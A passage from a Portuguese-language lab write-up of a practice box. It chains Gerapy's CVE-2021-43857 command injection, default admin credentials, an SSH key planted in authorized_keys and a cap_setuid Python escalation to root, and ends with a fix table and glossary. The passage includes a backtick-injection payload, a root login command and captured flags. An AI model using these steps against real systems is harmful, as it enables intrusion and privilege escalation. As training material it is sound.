ssh -i /tmp/pwn_key -o StrictHostKeyChecking=no app@192.168.134.24 "echo '4!m?C%7k@Xb?XNH0!>6K' | su -c 'id' root 2>&1"
```

### Saída obtida

```
Password: uid=0(root) gid=0(root) groups=0(root)
```

Senha válida. Com essa senha, qualquer usuário do sistema pode fazer `su root` e obter acesso root completo com GID 0 (diferente do método via capabilities, que mantém GID do usuário original).

---

## 12. Cadeia de exploração resumida

```
[22, 8000]  ← nmap -p- → scan detalhado
                ↓
[Gerapy 0.9.7 na porta 8000]
                ↓
[searchsploit gerapy] → CVE-2021-43857 (RCE autenticado)
                ↓
[POST /api/user/auth] → admin:admin → token válido
                ↓
[POST /api/project/create] → projeto "test" (id=1) criado
                ↓
[POST /api/project/test/parse] → {"spider":"`comando`"} → RCE como app
   ↑ nota: usar NOME do projeto na URL, não o ID numérico
                ↓
[RCE → plantar ~/.ssh/authorized_keys]
                ↓
[ssh -i /tmp/pwn_key app@192.168.134.24]
                ↓ /home/app/local.txt → 02a85610c2e673465cbe6ff76ebc3903
[getcap -r /] → /usr/bin/python3.10 cap_setuid=ep
                ↓
[python3.10 → os.setuid(0)] → root
                ↓ /root/proof.txt → 9d0d4d6e8cd4ee242a0392812a157c76

[Alternativa de privesc]
cat /etc/systemd/system/app.service → root:4!m?C%7k@Xb?XNH0!>6K
```

---

## 13. Tabela de causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| **RCE via parâmetro spider** (CVE-2021-43857) | O parâmetro `spider` é interpolado diretamente numa string de comando shell sem sanitização, permitindo injeção via backticks | Atualizar Gerapy para versão ≥ 0.9.8, onde o parâmetro é passado como argumento posicional sem invocar shell (`subprocess.run([...])`) em vez de `shell=True` |
| **Credenciais padrão admin:admin** | Gerapy não força troca de senha no primeiro acesso | Configurar senha forte no setup inicial; implementar política de senha mínima |
| **`cap_setuid` no Python 3.10** | Alguém atribuiu a capability `cap_setuid` ao Python para alguma finalidade (possivelmente o próprio Gerapy precisava de algum recurso privilegiado) | Remover a capability com `setcap -r /usr/bin/python3.10`; se a funcionalidade precisar de setuid, criar um wrapper mínimo e dar a capability apenas a ele |
| **Senha root em texto claro no systemd** | Administrador anotou a senha num comentário durante o setup e nunca removeu | Remover o comentário imediatamente; usar um gerenciador de segredos (HashiCorp Vault, etc.) para credenciais de serviço |

---

## 14. Checklist — o que sempre observar

- [ ] **Porta não-padrão (8000, 8080, 8443):** sempre investigar — frequentemente é uma aplicação em modo dev sem hardening
- [ ] **`http-title` no nmap:** revela o nome da aplicação de graça, sem necessidade de abrir o navegador
- [ ] **Header `Server:` expondo versão exata:** correlacionar imediatamente com `searchsploit` e NVD
- [ ] **"(Authenticated)" no título de exploit:** não descartar — investigar credenciais padrão antes
- [ ] **API REST com `Content-Type: application/json`:** usar curl com `-H "Content-Type: application/json"` e `-d '{...}'`, não formulários HTML
- [ ] **Ao criar recurso via API para usar num exploit:** guardar tanto o ID quanto o nome retornados — exploits públicos podem usar um ou outro
- [ ] **`getcap -r /`:** rodar sempre após obter shell inicial — capabilities são mais silenciosas que SUID e frequentemente esquecidas
- [ ] **`cap_setuid=ep` em interpretador de script (Python, Ruby, Perl):** explorar imediatamente com `os.setuid(0)` — equivale a root
- [ ] **Arquivos de serviço do systemd (`/etc/systemd/system/*.service`):** ler o conteúdo completo incluindo comentários — senhas e tokens ficam esquecidos ali
- [ ] **Mensagem de erro revelando saída de comando:** em injeção de comando cega, a mensagem de erro pode exibir a saída do comando executado — ler com atenção

---

## 15. Glossário

| Termo | Definição |
|---|---|
| **WSGI** | Web Server Gateway Interface — padrão de interface entre servidores web Python e frameworks como Django/Flask. `WSGIServer` é o servidor de desenvolvimento que vem com o Django; não deve ser usado em produção. |
| **Gerapy** | Painel web open-source para gerenciar projetos de web scraping com a biblioteca Scrapy. Repositório: https://github.com/Gerapy/Gerapy |
| **Scrapy** | Biblioteca Python para web scraping e crawling. Um "spider" no Scrapy é um robô que define como navegar e extrair dados de um site. |
| **RCE (Remote Code Execution)** | Categoria de vulnerabilidade onde um atacante consegue executar código arbitrário no servidor remoto sem ter acesso físico ou credenciais de sistema. |
| **Injeção de backtick** | Técnica de command injection onde comandos entre backticks (`` ` ``) são interpretados pelo shell antes de continuar a execução. Equivalente a `$(comando)`. |
| **Token de API** | Credencial de autenticação em formato de string aleatória. APIs REST modernas retornam um token após login bem-sucedido, que deve ser incluído no header `Authorization` das requisições seguintes. |
| **Capability (Linux)** | Mecanismo do kernel Linux que divide os privilégios root em permissões granulares. Em vez de um processo ser "root ou não-root", ele pode ter capabilities específicas. |
| **cap_setuid** | Capability que permite a um processo chamar a syscall `setuid()` para mudar seu UID para qualquer valor, incluindo 0 (root). Normalmente restrita a root. |
| **SUID** | Set User ID — bit de permissão em arquivos executáveis que faz o processo rodar com o UID do dono do arquivo (geralmente root) em vez do UID de quem executou. |
| **systemd** | Sistema de init e gerenciador de serviços do Linux moderno. Os arquivos `.service` em `/etc/systemd/system/` definem como serviços são iniciados. |
| **Reverse shell** | Técnica onde o servidor comprometido (vítima) inicia uma conexão de volta para o atacante, estabelecendo um canal de controle. O atacante fica "ouvindo" (`nc -lnvp PORTA`) enquanto aguarda a conexão. |
| **authorized_keys** | Arquivo em `~/.ssh/authorized_keys` que lista as chaves públicas SSH autorizadas a conectar naquela conta sem senha. Plantar uma chave pública ali é uma técnica de persistência. |
| **Token Django REST Framework** | Implementação específica de token de autenticação do DRF. O token é prefixado com `Token ` no header HTTP: `Authorization: Token abc123...` |
| **setuid(0)** | Syscall do Linux que muda o UID efetivo do processo para 0 (root). Com `cap_setuid`, qualquer processo pode chamá-la — não apenas root. |
| **NVD** | National Vulnerability Database — banco de dados oficial de CVEs mantido pelo NIST: https://nvd.nist.gov/ |
| **GTFOBins** | Base de dados de binários Unix que podem ser explorados para bypass de restrições de segurança, escalação de privilégios, etc.: https://gtfobins.github.io/ |
| **Exploit-DB** | Banco de dados público de exploits mantido pela Offensive Security: https://www.exploit-db.com/ |
| **NSE (Nmap Scripting Engine)** | Motor de scripts do Nmap que executa scripts Lua para detecção de serviços, vulnerabilidades e enumeração. Ativado com `-sC` (scripts padrão) ou `--script=nome`. |
| **SPA (Single Page Application)** | Aplicação web onde toda a interface roda em uma única página HTML, com o conteúdo carregado dinamicamente via JavaScript. A API e o frontend são separados — o login não redireciona para outra URL, apenas atualiza o estado interno. |
| **PTY (Pseudo-Terminal)** | Interface de terminal virtual que emula um terminal físico. Shells obtidas via reverse shell não têm PTY por padrão — sem ele, comandos interativos como `su`, `sudo` e editores de texto não funcionam. Estabilizar com `python3 -c 'import pty; pty.spawn("/bin/bash")'` cria um PTY. |
| **CORS (Cross-Origin Resource Sharing)** | Mecanismo HTTP que controla quais origens (domínios) podem fazer requisições à API. CORS permissivo (`GET POST PUT DELETE OPTIONS PATCH` para qualquer origem) indica ausência de hardening e é comum em aplicações internas. |
| **DRF (Django REST Framework)** | Biblioteca Python que adiciona suporte a APIs REST ao framework Django. Fornece autenticação por token, serialização de dados e roteamento de endpoints. O Gerapy é construído sobre DRF. |
| **syscall (System Call)** | Chamada ao kernel Linux para operações privilegiadas. `setuid()` e `setuid(0)` são exemplos de syscalls — o processo pede ao kernel para mudar seu UID. O kernel só permite isso se o processo tiver permissão (`cap_setuid` ou já ser root). |
